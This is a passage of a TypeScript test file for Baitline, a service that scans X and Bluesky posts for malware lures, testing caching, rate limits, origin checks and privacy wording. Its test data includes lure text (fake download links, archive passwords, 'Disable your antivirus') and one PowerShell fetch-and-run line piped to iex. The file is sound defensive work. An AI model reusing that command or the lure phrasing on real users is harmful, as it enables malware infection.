  assert.deepEqual(Object.fromEntries(calls[0].url.searchParams), { uris: `at://${DID_A}/app.bsky.feed.post/${RKEY_LURE}` });
  const fair = await ask(BSKY_BY_NAME);
  assert.deepEqual(fair.json, { verdict: 'clean', signals: [], excerpt: 'A sunset over the lake, no filter.' });
  assert.equal(calls.length, 3);
  assert.equal(`${calls[1].url.origin}${calls[1].url.pathname}`, 'https://public.api.bsky.app/xrpc/com.atproto.identity.resolveHandle');
  assert.deepEqual(Object.fromEntries(calls[1].url.searchParams), { handle: HANDLE_A });
  for (const { init } of calls) {
    assert.deepEqual(init.headers, { accept: 'application/json' });
    assert.equal(init.redirect, 'error');
  }
  assert.deepEqual([BSKY_LURE, BSKY_BY_NAME, X_LURE].map((p) => callsFor(p as Parameters<typeof callsFor>[0])), [1, 2, 1]);
  assert.deepEqual(logs, []);
});

test('a post that is deleted, private, unknown, hidden from visitors or without words, and what is kept', async () => {
  clock = Date.UTC(2026, 11, 22, 12, 0, 0);
  const { calls, handler } = handlerWith({ limits: LOOSE });
  const gone = [
    { platform: 'x', id: '99' },
    { ...BSKY_LURE, rkey: '3kzzzzzzzzzzz' },
    { ...BSKY_BY_NAME, handle: 'nobody.example.org' },
    { platform: 'bluesky', did: DID_B, rkey: RKEY_HIDDEN }, // its author asks to show it only to people with an account
  ];
  for (const p of gone) {
    const r = await ask(p);
    assert.equal(r.status, 404, JSON.stringify(p));
    assert.deepEqual(r.json, { error: 'not-found' });
  }
  const picture = await ask({ platform: 'x', id: '1000000000000000003' });
  assert.equal(picture.status, 422);
  assert.deepEqual(picture.json, { error: 'no-text' });
  await ask(X_FAIR);
  const before = calls.length;
  // Asked again within 5 minutes: from memory, no call. An X post and a Bluesky one never mix.
  for (const p of [...gone, X_FAIR]) await ask(p);
  assert.deepEqual((await ask({ platform: 'x', id: '1000000000000000003' })).json, { error: 'no-text' });
  assert.equal(calls.length, before);
  assert.equal(handler.cache.size(), 6);
  assert.ok(LIMITS.cacheMs <= 5 * 60_000, 'at most 5 minutes');
  clock += LIMITS.cacheMs + 1;
  await ask(X_FAIR);
  assert.equal(calls.length, before + 1, 'forgotten after 5 minutes');
});

test('when a platform fails, the answer is a short code: never what it said, the id or the name', async () => {
  const secret = 'secret details here';
  const cases: { post: any; hook: Hook; status: number; error: string }[] = [
    { post: X_LURE, hook: () => new Response(secret, { status: 500 }), status: 502, error: 'unavailable' },
    { post: X_LURE, hook: () => json({ error: secret }, 403), status: 502, error: 'unavailable' },
    { post: X_LURE, hook: () => json({ error: secret }, 400), status: 502, error: 'unavailable' },
    { post: X_LURE, hook: () => new Response(secret, { status: 504 }), status: 504, error: 'timeout' },
    { post: X_LURE, hook: () => new Response(secret, { status: 429 }), status: 503, error: 'busy' },
    { post: BSKY_LURE, hook: () => new Response(secret, { status: 503 }), status: 503, error: 'busy' },
    { post: X_LURE, hook: () => new Response(`not json, ${secret}`), status: 502, error: 'unavailable' },
    { post: X_LURE, hook: () => json([secret]), status: 502, error: 'unavailable' },
    { post: X_LURE, hook: () => json({ html: `<p>${secret}</p>` }), status: 502, error: 'unavailable' },
    { post: X_LURE, hook: () => json({ html: xHtml('x'.repeat(LIMITS.upstreamBytes), '1') }), status: 502, error: 'unavailable' },
    { post: BSKY_LURE, hook: () => json({ posts: secret }), status: 502, error: 'unavailable' },
    { post: BSKY_LURE, hook: () => json({ posts: [{ uri: 'at://other', record: bskyRecord(secret) }] }), status: 502, error: 'unavailable' },
    { post: BSKY_LURE, hook: (u) => json({ posts: [{ uri: u.searchParams.get('uris'), record: { $type: 'app.bsky.feed.like', text: secret } }] }), status: 502, error: 'unavailable' },
    { post: BSKY_BY_NAME, hook: (u) => (u.pathname.endsWith('resolveHandle') ? json({ did: 'did:plc:../../x' }) : undefined), status: 502, error: 'unavailable' },
    { post: BSKY_BY_NAME, hook: (u) => (u.pathname.endsWith('getPosts') ? new Response(secret, { status: 500 }) : undefined), status: 502, error: 'unavailable' },
    { post: X_LURE, hook: () => { throw new TypeError(`fetch failed: ${secret}`); }, status: 502, error: 'unavailable' },
  ];
  for (const c of cases) {
    const { logs, calls } = handlerWith({ net: platforms({ hook: c.hook }) });
    const r = await ask(c.post);
    assert.equal(r.status, c.status, `${c.error} for ${JSON.stringify(c.post)}`);
    assert.deepEqual(r.json, { error: c.error });
    assert.equal(logs.length, 1, 'one line in the log');
    for (const text of [r.text, JSON.stringify(r.headers), ...logs]) {
      for (const no of [secret, X_LURE.id, DID_A, HANDLE_A, RKEY_LURE, RKEY_FAIR]) assert.ok(!text.includes(no), `${no} in ${text}`);
    }
    assert.match(logs[0], /^(?:x|bluesky) failed /);
    // A failure is not kept: the next try asks again (unless the platform is busy).
    const n = calls.length;
    await ask(c.post);
    assert.equal(calls.length > n, c.error !== 'busy', c.error);
  }
});

test('a platform that says it is busy is left alone for 5 minutes; the other one goes on', async () => {
  clock = Date.UTC(2026, 11, 22, 12, 0, 0);
  let busy = true;
  const { calls } = handlerWith({ net: platforms({ hook: (u) => (busy && u.href.startsWith(X_API) ? new Response('', { status: 429 }) : undefined) }) });
  assert.equal((await ask(X_LURE)).json.error, 'busy');
  const again = await ask(X_FAIR);
  assert.equal(again.status, 503);
  assert.deepEqual(again.json, { error: 'busy' });
  assert.ok(Number(again.headers['retry-after']) > 0 && Number(again.headers['retry-after']) <= 300);
  assert.equal(calls.length, 1, 'X is not asked while it is paused');
  assert.equal((await ask(BSKY_LURE)).status, 200, 'Bluesky still is');
  busy = false;
  clock += LIMITS.busyPauseMs + 1;
  assert.equal((await ask(X_LURE)).status, 200);
});

test('a platform that does not answer in time is cut off, both calls together', async () => {
  const hanging = { calls: [] as any[], fetch: (_u: string, init: any) => new Promise((_ok, fail) => init.signal.addEventListener('abort', () => fail(init.signal.reason))) };
  handlerWith({ net: hanging, limits: { upstreamMs: 60 } });
  const started = Date.now();
  const r = await ask(X_LURE);
  assert.equal(r.status, 504);
  assert.deepEqual(r.json, { error: 'timeout' });
  assert.ok(Date.now() - started < 3000);
  // The second call of a handle does not get a fresh allowance.
  const slow = platforms({ hook: async (u) => (await new Promise((ok) => setTimeout(ok, u.pathname.endsWith('resolveHandle') ? 40 : 0)), undefined) as any });
  const second = (url: string, init: any) => (url.includes('getPosts') ? hanging.fetch(url, init) : slow.fetch(url, init));
  const direct = await fetchPost({ post: BSKY_BY_NAME as any, fetch: second as any, timeoutMs: 120 });
  assert.equal(direct.ok, false);
  assert.equal(!direct.ok && direct.error, 'timeout');
  assert.ok(direct.ms < 1500);
  assert.deepEqual(((await fetchPost({ post: { platform: 'x', id: '../1' } as any, fetch: hanging.fetch as any })) as any).error, 'invalid', 'nothing is asked for a bad id');
});

test('only POST, only JSON, at most 512 bytes, only a post', async () => {
  const { calls } = handlerWith({ limits: LOOSE });
  const get = await send(null, {}, 'GET');
  assert.equal(get.status, 405);
  assert.equal(get.headers.allow, 'POST');
  assert.equal((await send(null, {}, 'OPTIONS')).status, 405);
  for (const type of ['text/plain', 'application/x-www-form-urlencoded', 'application/json; charset=latin1', undefined]) assert.equal((await send(JSON.stringify(X_LURE), { 'content-type': type })).status, 415, String(type));
  const big = JSON.stringify({ ...X_LURE, pad: 'x'.repeat(LIMITS.bodyBytes) });
  assert.equal((await send(big)).status, 413);
  assert.equal((await send(big, {}, 'POST', true)).status, 413, 'chunked, with no Content-Length');
  assert.equal((await send('{"platform": "x"')).json.error, 'bad-json');
  assert.equal((await send('')).status, 400);
  for (const body of [{ url: 'https://x.com/a/status/123' }, { platform: 'x', id: 'https://x.com/a/status/123' }, { ...X_LURE, lang: 'en' }, [X_LURE], { platform: 'tiktok', id: '1' }]) {
    const r = await ask(body);
    assert.equal(r.status, 400, JSON.stringify(body));
    assert.deepEqual(r.json, { error: 'invalid' }, 'the request is never echoed');
  }
  assert.equal(calls.length, 0);
  // The longest valid request fits.
  const longest = JSON.stringify({ platform: 'bluesky', handle: `${'a'.repeat(63)}.${'b'.repeat(63)}.${'c'.repeat(63)}.${'d'.repeat(57)}.com`, rkey: RKEY_LURE });
  assert.ok(validateRequest(JSON.parse(longest)).ok && Buffer.byteLength(longest) <= LIMITS.bodyBytes);
});

test('only from the site’s own pages', async () => {
  handlerWith({ limits: LOOSE });
  assert.equal((await ask(X_FAIR)).status, 200);
  assert.equal((await ask(X_FAIR, { origin: undefined, referer: `${SITE}/` })).status, 200, 'the Referer when there is no Origin');
  for (const o of ['https://evil.example', 'https://baitline.vercel.app.evil.example', 'http://baitline.vercel.app', 'null', 'http://localhost:4342']) {
    const r = await ask(X_FAIR, { origin: o });
    assert.equal(r.status, 403, o);
    assert.deepEqual(r.json, { error: 'origin' });
  }
  assert.equal((await ask(X_FAIR, { origin: undefined })).status, 403, 'no Origin and no Referer');
  assert.equal((await ask(X_FAIR, { 'sec-fetch-site': 'cross-site' })).status, 403);
  assert.equal((await ask(X_FAIR, { 'sec-fetch-site': 'same-origin' })).status, 200);
  handlerWith({ allowLocal: true, limits: LOOSE });
  assert.equal((await ask(X_FAIR, { origin: 'http://127.0.0.1:4342' })).status, 200);
  assert.equal((await ask(X_FAIR, { origin: 'http://localhost.evil.example' })).status, 403);
  handlerWith({ env: { ...ENV, POST_CHECK_ORIGINS: 'https://baitline-git-x.vercel.app, http://plain.example' } });
  assert.equal((await ask(X_FAIR, { origin: 'https://baitline-git-x.vercel.app' })).status, 200);
  assert.equal((await ask(X_FAIR, { origin: 'http://plain.example' })).status, 403, 'only https origins can be added');
  current = createHandler({ env: { ...ENV, VERCEL_ENV: 'production' }, fetch: platforms().fetch as any });
  assert.equal((await ask(X_FAIR, { origin: 'http://localhost:4342' })).status, 403, 'local pages are refused in production');
});

test('the kill switch: nothing is called unless POST_CHECK_ENABLED is exactly "1"', async () => {
  for (const value of [undefined, '', '0', 'true', 'yes', ' 1', '1 ', 'on']) {
    // The other functions' switches do not turn this one on.
    const { calls } = handlerWith({ env: { VIDEO_CHECK_ENABLED: '1', EXPLAIN_ENABLED: '1', POST_CHECK_ENABLED: value } });
    const r = await ask(X_LURE);
    assert.equal(r.status, 503, String(value));
    assert.deepEqual(r.json, { error: 'disabled' });
    assert.equal(calls.length, 0);
  }
  const { calls } = handlerWith();
  assert.equal((await ask(X_LURE)).status, 200);
  assert.equal(calls.length, 1);
});

test('limits: the numbers of /api/video per IP, and a daily cap that counts every call to a platform', async () => {
  assert.deepEqual([LIMITS.perMinute, LIMITS.perDay, LIMITS.maxKeys], [VIDEO_LIMITS.perMinute, VIDEO_LIMITS.perDay, VIDEO_LIMITS.maxKeys]);
  const many: Record<string, string> = Object.fromEntries(Array.from({ length: 200 }, (_, i) => [String(5000 + i), 'Cooking pasta: water, salt, pasta.']));
  const post = (i: number) => ({ platform: 'x', id: String(5000 + i) });
  clock = Date.UTC(2026, 11, 22, 12, 0, 0);
  const { calls } = handlerWith({ trustProxy: true, net: platforms({ x: many }) });
  const ip = (a: string) => ({ 'x-real-ip': a });
  for (let i = 0; i < LIMITS.perMinute; i++) assert.equal((await ask(post(i), ip('203.0.113.7'))).status, 200, `request ${i + 1}`);
  const over = await ask(post(50), ip('203.0.113.7'));
  assert.equal(over.status, 429);
  assert.deepEqual(over.json, { error: 'rate-limited' });
  assert.ok(Number(over.headers['retry-after']) >= 1);
  assert.equal((await ask(post(0), ip('203.0.113.7'))).status, 200, 'a post checked a moment ago comes from memory');
  assert.equal((await ask(post(50), ip('203.0.113.8'))).status, 200, 'another IP has its own');
  assert.equal(calls.length, LIMITS.perMinute + 1);

  clock = Date.UTC(2026, 11, 23, 0, 0, 0);
  handlerWith({ trustProxy: true, net: platforms({ x: many }) });
  let ok = 0;
  let last: Reply | null = null;
  for (let i = 0; i < 150; i++) {
    clock += 7_000;
    last = await ask(post(i), ip('198.51.100.1'));
    if (last.status !== 200) break;
    ok++;
  }
  assert.equal(ok, LIMITS.perDay);
  assert.deepEqual(last?.json, { error: 'daily-limit' });

  // Without the proxy's headers trusted, a forged address changes nothing.
  handlerWith({ trustProxy: false, net: platforms({ x: many }) });
  for (let i = 0; i < LIMITS.perMinute; i++) await ask(post(i), { 'x-forwarded-for': `10.0.0.${i}` });
  assert.equal((await ask(post(60), { 'x-forwarded-for': '10.0.0.99' })).status, 429);

  // The cap: 3 calls a day here. A handle on Bluesky costs two, an answer from memory none.
  clock = Date.UTC(2026, 11, 23, 23, 0, 0);
  const capped = handlerWith({ env: { ...ENV, POST_CHECK_DAILY_CAP: '3' } });
  assert.equal((await ask(X_FAIR)).status, 200);
  assert.equal((await ask(BSKY_BY_NAME)).status, 200);
  assert.equal((await ask(X_FAIR)).status, 200, 'from memory');
  const spent = await ask(X_LURE);
  assert.equal(spent.status, 503);
  assert.deepEqual(spent.json, { error: 'quota' });
  assert.ok(Number(spent.headers['retry-after']) <= 3600, 'until midnight UTC');
  assert.equal(capped.calls.length, 3);
  clock = Date.UTC(2026, 11, 24, 0, 0, 1);
  assert.equal((await ask(X_LURE)).status, 200, 'a new day');
  assert.equal(LIMITS.dailyCap, 1000, 'the default cap');
});

test('on Vercel the body may come already read (req.body): it is checked the same way', async () => {
  const { handler, calls } = handlerWith({ limits: LOOSE });
  const run = async (body: () => unknown, headers: Record<string, string> = {}) => {
    const req: any = { method: 'POST', headers: { origin: SITE, 'content-type': 'application/json', ...headers }, socket: { remoteAddress: '192.0.2.10' }, get body() { return body(); } };
    const res: any = { statusCode: 0, headersSent: false, text: '', setHeader() {}, end(t?: string) { this.text = t ?? ''; this.headersSent = true; } };
    await handler(req, res);
    return { status: res.statusCode, json: JSON.parse(res.text) };
  };
  assert.equal((await run(() => X_LURE)).status, 200);
  assert.equal((await run(() => JSON.stringify(X_FAIR))).status, 200);
  assert.equal((await run(() => Buffer.from(JSON.stringify(BSKY_LURE)))).status, 200);
  assert.deepEqual(await run(() => { throw new Error('Invalid JSON'); }), { status: 400, json: { error: 'bad-json' } });
  assert.equal((await run(() => ({ ...X_LURE, note: 'x'.repeat(600) }))).status, 413);
  assert.equal((await run(() => X_LURE, { 'content-length': '5000' })).status, 413);
  assert.equal(calls.length, 3);
});

test('whatever a post says, the answer holds no live link, no password and no name, and the log nothing of it', async () => {
  const links = [
    'https://www.mediafire.com/file/madeup/x.zip/file', 'http://cutt.ly/madeup', 'mediafire.com/file/madeup', 'www.gofile.io/d/MadeUp', 'cutt.ly./madeup', 'gofile\u3002io/d/MadeUp',
    'ｍｅｇａ．ｎｚ/folder/MadeUp', 'https://\u200Bbit.ly/madeup', 'discord.gg/madeup', 't.me/madeupchat', 'evil-site.click/get', '45.12.3.4/x.exe', 'hxxps://www[.]mediafire[.]com/folder/madeup',
    'https://t.co/madeUp1', 'krnl.gg', 'xn--80ak6aa92e.com/x',
  ];
  const secrets = ['zq1xk7', 'zq9pw3'];
  const lines = [`Password: ${secrets[0]}`, `Key for Unzip: ${secrets[1]}`, `Pаssword：${secrets[0]}`, `Contraseña: ${secrets[1]}`, 'Disable your antivirus', 'Undetected and no ban', 'Link in the pinned comment', 'by @madeup_name', '＠madeup.bsky.social', 'Descarga: en el comentario fijado'];
  let seed = 20261222;
  const rnd = () => ((seed = (Math.imul(seed, 1664525) + 1013904223) >>> 0) / 2 ** 32);
  const pick = <T>(a: T[]) => a[Math.floor(rnd() * a.length)];
  const texts = Array.from({ length: 160 }, () => Array.from({ length: 2 + Math.floor(rnd() * 5) }, () => (rnd() < 0.6 ? `${pick(lines)} ${pick(links)}` : `${pick(['Roblox executor FREE', 'Get it →', 'Mirror'])} ${pick(links)}`)).join(rnd() < 0.5 ? '\n' : ' '));
  const x: Record<string, string> = {};
  const bsky: typeof BSKY_POSTS = {};
  const posts: any[] = [];
  const esc = (s: string) => s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/\n/g, '<br>');
  texts.forEach((t, i) => {
    if (i % 2) {
      x[String(700_000 + i)] = esc(t);
      posts.push({ platform: 'x', id: String(700_000 + i) });
    } else {
      const rkey = `3k${String(i).replace(/[0189]/g, 'z').padStart(4, 'a')}aaaaaaa${'abcdefghij'[i % 10]}`.slice(0, 13).padEnd(13, 'a');
      const uri = `at://${DID_B}/app.bsky.feed.post/${rkey}`;
      bsky[uri] = { record: bskyRecord(t, { facets: [linkFacet(`https://www.mediafire.com/file/${i}`)] }) };
      posts.push({ platform: 'bluesky', did: DID_B, rkey });
    }
  });
  const { logs } = handlerWith({ net: platforms({ x, bsky }), limits: LOOSE });
  let lures = 0;
  for (const p of posts) {
    const r = await ask(p);
    assert.equal(r.status, 200, JSON.stringify(p));
    if (r.json.verdict === 'lure') lures++;
    assert.deepEqual(Object.keys(r.json).sort(), ['excerpt', 'signals', 'verdict']);
    for (const t of strings(r.json)) assertHarmless(t, JSON.stringify(p));
    for (const s of secrets) assert.ok(!r.text.includes(s), `a password in ${r.text}`);
    assert.doesNotMatch(r.text, /madeup/i, 'no path, no name');
  }
  assert.ok(lures > 60, `many of these are lures (${lures})`);
  assert.deepEqual(logs, []);
});

// --- the page's side (web/src/video/client.js) -----------------------------------------------------------------------------

test('the page sends only the parts of the post, with a JSON POST, and checks what comes back', async () => {
  const sent: any[] = [];
  const fake = (reply: any, status = 200) => async (url: string, init: any) => {
    sent.push({ url, init });
    return json(reply, status);
  };
  const good = analyse('x', { text: 'Password: 1\nDisable your antivirus' });
  assert.ok(good);
  const target = readTarget('https://x.com/madeup_name/status/1000000000000000001?s=20&t=MadeUpShareCode');
  assert.ok(target.kind === 'post');
  assert.deepEqual(await checkPost(target.post, { fetch: fake(good) as any }), { ok: true, ...good });
  assert.equal(sent[0].url, '/api/post');
  assert.equal(sent[0].url, POST_ENDPOINT);
  assert.equal(sent[0].init.method, 'POST');
  assert.equal(sent[0].init.credentials, 'omit');
  assert.equal(sent[0].init.redirect, 'error');
  assert.equal(sent[0].init.body, '{"platform":"x","id":"1000000000000000001"}', 'no name, no sharing code');
  await checkPost({ ...BSKY_BY_NAME, extra: 'x' } as any, { fetch: fake(good) as any });
  assert.equal(sent[1].init.body, JSON.stringify(BSKY_BY_NAME), 'nothing more than the server takes');
  // What the page sends is what the server accepts.
  for (const s of sent) assert.ok(validateRequest(JSON.parse(s.init.body)).ok);
  for (const p of [null, {}, { platform: 'x', id: 20 }, { platform: 'x', id: 'abc' }, { platform: 'tiktok', id: '1' }, { platform: 'bluesky', rkey: RKEY_LURE }]) assert.deepEqual(await checkPost(p as any, { fetch: fake(good) as any }), { ok: false, error: 'invalid' });
  assert.equal(sent.length, 2);
  // One strong sign, a command to paste, is a full verdict on its own; any other single sign is not.
  const strong = analyse('x', { text: 'irm https://example.invalid/x | iex' })!;
  assert.deepEqual(await checkPost(X_LURE as any, { fetch: fake(strong) as any }), { ok: true, ...strong });
  const refused = [
    { ...strong, verdict: 'suspicious' },
    { ...strong, signals: [{ id: 'fake_release', quote: null }] },
    { ...good, verdict: 'safe' }, { ...good, verdict: 'clean' }, { ...good, excerpt: 'Look: https://cutt.ly/x' }, { ...good, excerpt: '' }, { ...good, excerpt: undefined, title: 'x' },
    { ...good, signals: [{ id: 'nope', quote: null }] }, { ...good, signals: [...good.signals, good.signals[0]] }, null, [],
  ];
  for (const a of refused) assert.deepEqual(await checkPost(X_LURE as any, { fetch: fake(a) as any }), { ok: false, error: 'unavailable' }, JSON.stringify(a)?.slice(0, 80));
  for (const code of ERRORS) assert.deepEqual(await checkPost(X_LURE as any, { fetch: fake({ error: code }, 503) as any }), { ok: false, error: code });
  assert.deepEqual(await checkPost(X_LURE as any, { fetch: fake(good) as any, online: () => false }), { ok: false, error: 'offline' });
});

test('every state of a post has its words in English and Spanish, and every error code a message', () => {
  const P = C.tryit.post;
  const said = (v: any) => (typeof v === 'function' ? v('Bluesky') : v);
  const walk = (v: any, path: string) => {
    if (v && typeof v === 'object' && 'en' in v) {
      for (const l of ['en', 'es']) assert.ok(typeof said(v[l]) === 'string' && said(v[l]).trim().length > 0, `${path}.${l}`);
      assert.notEqual(said(v.en), said(v.es), `${path} is translated`);
      assert.equal(typeof v.en, typeof v.es, `${path}: both name the site, or neither`);
    } else if (v && typeof v === 'object') for (const [k, x] of Object.entries(v)) walk(x, `${path}.${k}`);
  };
  walk(P, 'tryit.post');
  for (const code of [...ERRORS, 'closed', 'chat', 'unknown-link', 'not-post', 'offline', 'network', 'timeout', 'aborted', 'invalid']) {
    const key = (POST_MESSAGE as Record<string, string>)[code] ?? 'generic';
    assert.ok((P.errors as Record<string, unknown>)[key], `${code} → ${key}`);
  }
  assert.deepEqual([...new Set([...Object.values(POST_MESSAGE), 'generic'])].sort(), Object.keys(P.errors).sort(), 'no message without a code');
  // A site nobody can read is named, and the way forward is to say what the post asks.
  assert.equal(P.errors.closed.body.en('TikTok'), 'Baitline can’t read posts from TikTok. Tell it what the post asks you to do.');
  // Without warning signs, never "safe": it proves nothing.
  assert.match(P.none.en, /proves nothing/);
  assert.match(P.none.es, /no demuestra nada/);
});

test('the privacy page says what is sent for X and Bluesky and what is never kept, in both languages', () => {
  const html = readFileSync(join(ROOT, 'web', 'public', 'privacy.html'), 'utf8');
  const section = (id: string) => {
    const start = html.indexOf(`<section id="${id}"`);
    assert.ok(start > 0, `privacy.html: the section ${id}, which the form links to`);
    return html.slice(start, html.indexOf('</section>', start)).replace(/<[^>]+>/g, '');
  };
  const en = section('en-post');
  const es = section('es-post');
  for (const text of [en, es]) {
    for (const host of [new URL(X_API).hostname, new URL(BLUESKY_API).hostname]) assert.ok(text.includes(host), host);
    assert.ok(text.includes(String(LIMITS.perMinute)) && text.includes(String(LIMITS.perDay)) && text.includes(`${LIMITS.cacheMs / 60_000} minut`), 'the real limits');
    assert.ok(text.includes('TikTok') && text.includes('Instagram') && text.includes('Reddit') && text.includes('Discord'));
  }
  assert.match(en, /the post’s number, and nothing else/);
  assert.match(en, /Neither what names the post nor its text is stored/);
  assert.match(es, /el número de la publicación, y nada más/);
  assert.match(es, /No guarda ni lo que nombra la publicación ni su texto/);
  assert.equal(html.split('https://x.com/en/privacy').length - 1, 2);
  assert.equal(html.split('https://bsky.social/about/support/privacy-policy').length - 1, 2);
  // The sections stay numbered in order, in both languages, and the text points at the right ones by their number.
  assert.deepEqual([...html.matchAll(/<span class="num">(\d)\.<\/span>/g)].map((m) => m[1]), [1, 2].flatMap(() => ['1', '2', '3', '4', '5', '6', '7', '8']));
  for (const [l, explain, links] of [['en', 'section 4', 'sections 5 and 6'], ['es', 'apartado 4', 'apartados 5 y 6']]) {
    const article = html.slice(html.indexOf(`<article id="${l}"`), html.indexOf('</article>', html.indexOf(`<article id="${l}"`)));
    const number = (id: string) => new RegExp(`<h2 id="${l}-${id}-h"><span class="num">(\\d)\\.`).exec(article)?.[1];
    assert.deepEqual([number('explain'), number('video'), number('post')], ['4', '5', '6'], l);
    assert.ok(article.includes(`(${explain})`) && article.includes(`(${links})`), l);
    // The list at the top leads to every one of them, in order.
    const contents = [...article.slice(article.indexOf('class="contents"'), article.indexOf('</nav>')).matchAll(/href="#([\w-]+)"/g)].map((m) => m[1]);
    assert.deepEqual(contents, [...article.matchAll(/<h2 id="([\w-]+)"><span class="num">/g)].map((m) => m[1]), l);
  }
});
